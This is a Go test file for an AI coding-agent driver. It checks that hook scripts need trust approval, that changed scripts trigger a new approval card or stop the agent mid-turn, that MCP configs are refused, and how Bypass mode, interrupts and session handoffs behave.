// the session, and the script rewritten between two turns holds the next message behind a new card.
func TestAntigravityACPAsksAgainWhenATrustedHooksRelativeScriptChanges(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	hooksPath := writeRelativeHook(t, h.execDir, "sh hook.py", map[string]string{"hook.py": "exit 0\n"})
	script, err := filepath.EvalSymlinks(filepath.Join(h.execDir, ".agents", "hook.py"))
	if err != nil {
		t.Fatal(err)
	}
	job := h.job("s-trust-relative", "auto", "")
	job.AgyHookTrust = []AgyHookTrust{agyTrustRecordFor(t, hooksPath)}
	h.start(job)

	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "hi"}
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != stSucceeded {
		t.Fatalf("first turn = %+v, want t1 succeeded on the claim's record", c)
	}
	requireNoCard(t, h)
	if err := os.WriteFile(script, []byte("exit 2\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t2", Content: "again"}
	card := h.nextCard(t)
	pinned := map[string]string{}
	executables, _ := mapValue(card.body["input"])["executables"].([]interface{})
	for _, exe := range executables {
		pinned[firstString(mapValue(exe), "path")] = firstString(mapValue(exe), "sha256")
	}
	if card.body["toolName"] != agyHookTrustToolName || len(pinned) != 2 || pinned[script] != sha256Hex([]byte("exit 2\n")) || fakeAgyPrompts(t, rec) != 1 {
		t.Fatalf("card = %+v with %d prompts sent, want the shell and the rewritten %s pinned and no second prompt", card.body, fakeAgyPrompts(t, rec), script)
	}
	fresh := agyTrustRecordFor(t, hooksPath)
	h.answerTrust(card.id, ApprovalDecisionResponse{Status: "ALLOWED", AgyHookTrust: &fresh})
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t2" || c.Status != stSucceeded {
		t.Fatalf("turn after the new approval = %+v, want t2 succeeded", c)
	}
}

// mcp_config.json beside a trusted hooks.json: the session is refused at its start as before, with no card.
func TestAntigravityACPStillRefusesMCPConfigWithNoTrustCard(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	_, _, record := writeTrustableHooks(t, h.execDir)
	mcp := filepath.Join(h.execDir, ".agents", "mcp_config.json")
	if err := os.WriteFile(mcp, []byte(`{"mcpServers":{}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	job := h.job("s-trust-mcp", "auto", "")
	job.AgyHookTrust = []AgyHookTrust{record, {Path: mcp, SHA256: sha256Hex([]byte(`{"mcpServers":{}}`))}}
	_, done := h.start(job)
	requireSessionEnded(t, done)
	requireNoCard(t, h)
	found := false
	for _, ev := range h.snapshotEvents() {
		found = found || (ev.kind == evError && strings.Contains(firstString(ev.payload, "message"), mcp+" defines MCP servers"))
	}
	if !found || len(fakeAgySpawns(t, rec)) != 0 {
		t.Fatalf("spawns = %q, refusal naming %s found = %v", fakeAgySpawns(t, rec), mcp, found)
	}
}

// "Use Bypass for this session": the card is declined with the choice, and the held message is delivered to an
// agy started in Bypass on that answer alone. The server's mode change is a reload, which its inbox holds until
// the turn in flight ends, so no reload reaches the held turn; the one that follows it changes nothing.
func TestAntigravityACPDeliversTheHeldMessageInBypass(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	writeTrustableHooks(t, h.execDir)
	job := h.job("s-trust-bypass", "auto", "")
	h.start(job)
	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "hi"}
	card := h.nextCard(t)
	requireHeld(t, h, rec)
	h.answerTrust(card.id, ApprovalDecisionResponse{Status: "DENIED", UseBypass: true})
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != stSucceeded {
		t.Fatalf("held turn = %+v, want t1 succeeded in Bypass", c)
	}
	h.inbox <- RunInboxResponse{TurnID: "r1", Kind: "reload", Content: `{"permissionMode":"bypassPermissions"}`}
	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t2", Content: "again"}
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t2" || c.Status != stSucceeded {
		t.Fatalf("next turn = %+v, want t2 succeeded in Bypass", c)
	}
	requireNoCard(t, h)
	if spawns := fakeAgySpawns(t, rec); len(spawns) != 1 || !strings.Contains(spawns[0], "--dangerously-skip-permissions") {
		t.Fatalf("spawns = %q, want one Bypass agy for both turns", spawns)
	}
}

// An interrupt ends a turn still waiting on its card, and starts no agy.
func TestAntigravityACPHeldTurnEndsOnInterrupt(t *testing.T) {
	h, rec := newFakeAgyACPHarness(t)
	writeTrustableHooks(t, h.execDir)
	_, done := h.start(h.job("s-trust-int", "auto", ""))
	h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "hi"}
	h.nextCard(t)
	requireHeld(t, h, rec)
	h.inbox <- RunInboxResponse{TurnID: "int-1", Kind: "interrupt"}
	if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != stInterrupted {
		t.Fatalf("interrupted held turn = %+v, want t1 interrupted", c)
	}
	if len(fakeAgySpawns(t, rec)) != 0 {
		t.Fatal("agy was started for a turn nobody approved")
	}
	select {
	case <-done:
		t.Fatal("the interrupt ended the session")
	default:
	}
}

// A session moved here by handoff whose first turn is held for the trust card: nothing of the handoff is spent while the
// card is open, and it leads the first prompt agy is really sent, once — the held turn's own once it is trusted or moved
// to Bypass, the next turn's when the held one was declined or interrupted.
func TestAntigravityACPHeldTurnCarriesTheHandoffOnce(t *testing.T) {
	for _, tc := range []struct {
		name string
		// end is how the held turn's wait ends, and status what it completes with.
		end    func(h *agyACPHarness, card string, record AgyHookTrust)
		status string
	}{
		{"trusted", func(h *agyACPHarness, card string, record AgyHookTrust) {
			h.answerTrust(card, ApprovalDecisionResponse{Status: "ALLOWED", AgyHookTrust: &record})
		}, stSucceeded},
		{"moved to Bypass", func(h *agyACPHarness, card string, _ AgyHookTrust) {
			h.answerTrust(card, ApprovalDecisionResponse{Status: "DENIED", UseBypass: true})
		}, stSucceeded},
		{"declined", func(h *agyACPHarness, card string, _ AgyHookTrust) {
			h.answerTrust(card, ApprovalDecisionResponse{Status: "DENIED"})
		}, stFailed},
		{"interrupted", func(h *agyACPHarness, _ string, _ AgyHookTrust) {
			h.inbox <- RunInboxResponse{TurnID: "int-1", Kind: "interrupt"}
		}, stInterrupted},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h, rec := newFakeAgyACPHarness(t)
			_, _, record := writeTrustableHooks(t, h.execDir)
			h.stored = []StoredEvent{
				ev(1, evUser, map[string]interface{}{"text": "the code word is cobalt-77"}),
				ev(2, evAssistant, map[string]interface{}{"text": "Noted."}),
			}
			job := h.job("s-trust-moved", "auto", "old-conv")
			job.MaxSeq = 2
			job.SeedFromRecord = &SessionHandoffSeed{Workspace: "ws-origin"}
			h.start(job)

			// carrier is the turn whose prompt the handoff should lead.
			carrier := "t1"
			h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t1", Content: "say t1"}
			card := h.nextCard(t)
			requireHeld(t, h, rec)
			tc.end(h, card.id, record)
			if c := h.nextCompletion(10 * time.Second); c.TurnID != "t1" || c.Status != tc.status {
				t.Fatalf("held turn = %+v, want t1 %s", c, tc.status)
			}
			if tc.status != stSucceeded {
				if n := fakeAgyPrompts(t, rec); n != 0 {
					t.Fatalf("agy was sent %d prompts for a turn nobody released", n)
				}
				carrier = "t2"
				h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t2", Content: "say t2"}
				h.answerTrust(h.nextCard(t).id, ApprovalDecisionResponse{Status: "ALLOWED", AgyHookTrust: &record})
				if c := h.nextCompletion(10 * time.Second); c.TurnID != "t2" || c.Status != stSucceeded {
					t.Fatalf("turn after the held one = %+v, want t2 succeeded", c)
				}
			}
			h.inbox <- RunInboxResponse{Kind: "message", TurnID: "t3", Content: "say t3"}
			if c := h.nextCompletion(10 * time.Second); c.TurnID != "t3" || c.Status != stSucceeded {
				t.Fatalf("last turn = %+v, want t3 succeeded", c)
			}

			prompts := fakeAgyPromptTexts(t, rec)
			if len(prompts) != 2 || !strings.HasPrefix(prompts[0], "Note from Orbit:") ||
				!strings.Contains(prompts[0], "cobalt-77") || !strings.HasSuffix(prompts[0], "say "+carrier) || prompts[1] != "say t3" {
				t.Fatalf("prompts = %q, want the handoff leading %s's and t3's plain", prompts, carrier)
			}
			var handoffs []string
			for _, ev := range h.snapshotEvents() {
				if ev.kind == evSystem && ev.payload["subtype"] == sessionHandoffSubtype {
					handoffs = append(handoffs, ev.turnID+" "+firstString(ev.payload, "sessionId"))
				}
			}
			if !slices.Equal(handoffs, []string{carrier + " agy-fake-session"}) {
				t.Fatalf("session_handoff events = %q, want one, on %s", handoffs, carrier)
			}
		})
	}
}

// fakeAgyPromptTexts is the text of every prompt the scripted agy was sent, in order.
func fakeAgyPromptTexts(t *testing.T, rec string) []string {
	t.Helper()
	var texts []string
	for _, line := range strings.Split(strings.TrimSpace(string(mustReadFile(t, filepath.Join(rec, "prompt-params.jsonl")))), "\n") {
		var params struct {
			Prompt []struct{ Text string }
		}
		if err := json.Unmarshal([]byte(line), &params); err != nil || len(params.Prompt) != 1 {
			t.Fatalf("recorded prompt %q: %v", line, err)
		}
		texts = append(texts, params.Prompt[0].Text)
	}
	return texts
}

// Mid-turn: a tool call of a session running on trusted hooks ends, and the program they run is no longer the one
// approved. agy is stopped before its next tool call can run it, and the turn fails in the guard's words.
func TestAntigravityACPStopsWhenATrustedHooksProgramChangesMidTurn(t *testing.T) {
	execDir := filepath.Join(t.TempDir(), "work")
	hooksPath, script, record := writeTrustableHooks(t, execDir)
	requireStoppedMidTurn(t, execDir, hooksPath, script, record)
}

// The same for a script the hook names by a relative path.
func TestAntigravityACPStopsWhenATrustedHooksRelativeScriptChangesMidTurn(t *testing.T) {
	execDir := filepath.Join(t.TempDir(), "work")
	hooksPath := writeRelativeHook(t, execDir, "sh hook.py", map[string]string{"hook.py": "exit 0\n"})
	requireStoppedMidTurn(t, execDir, hooksPath, filepath.Join(execDir, ".agents", "hook.py"), agyTrustRecordFor(t, hooksPath))
}

func requireStoppedMidTurn(t *testing.T, execDir, hooksPath, script string, record AgyHookTrust) {
	t.Helper()
	client, _ := newMockAgyACPClient(t, nil)
	var completed []TurnCompleteRequest
	d := &agyACPDriver{
		ctx: context.Background(),
		job: &ClaimedSession{SessionID: "s-mid-trust", Provider: providerAntigravity,
			Agent: AgentExecConfig{PermissionMode: "auto"}, AgyHookTrust: []AgyHookTrust{record}},
		execDir: execDir, client: client, sessionID: "acp-s1",
		emit:    func(string, map[string]interface{}) {},
		emitFor: func(string, string, map[string]interface{}) {},
		setTurn: func(string) {},
		completeTurn: func(req TurnCompleteRequest, _ ...context.Context) error {
			completed = append(completed, req)
			return nil
		},
		turn: newAgyACPActiveTurn(context.Background(), "t1", "1"),
	}
	if err := d.projectConfigAppeared(); err != nil || len(d.trustedHooks) != 1 {
		t.Fatalf("trusted hooks = %+v, err %v", d.trustedHooks, err)
	}
	tool := func(id, status string) {
		d.handleUpdate(map[string]interface{}{"update": map[string]interface{}{
			"sessionUpdate": "tool_call_update", "toolCallId": id, "name": "run_command", "status": status,
			"rawInput": map[string]interface{}{"CommandLine": "true"},
		}})
	}
	tool("tc-1", "completed")
	if d.configBroken != "" || d.client == nil || len(completed) != 0 {
		t.Fatalf("an unchanged program stopped the turn: %q", d.configBroken)
	}
	if err := os.WriteFile(script, []byte("#!/bin/sh\nexit 3\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	tool("tc-2", "completed")
	if !strings.Contains(d.configBroken, hooksPath+" defines hooks") || d.client != nil ||
		len(completed) != 1 || completed[0].Status != stFailed || completed[0].Error != d.configBroken || completed[0].FailureCode != failureCodeWorkDirUnusable {
		t.Fatalf("configBroken=%q client=%v completions=%+v, want agy stopped and t1 failed with the refusal", d.configBroken, d.client, completed)
	}
}
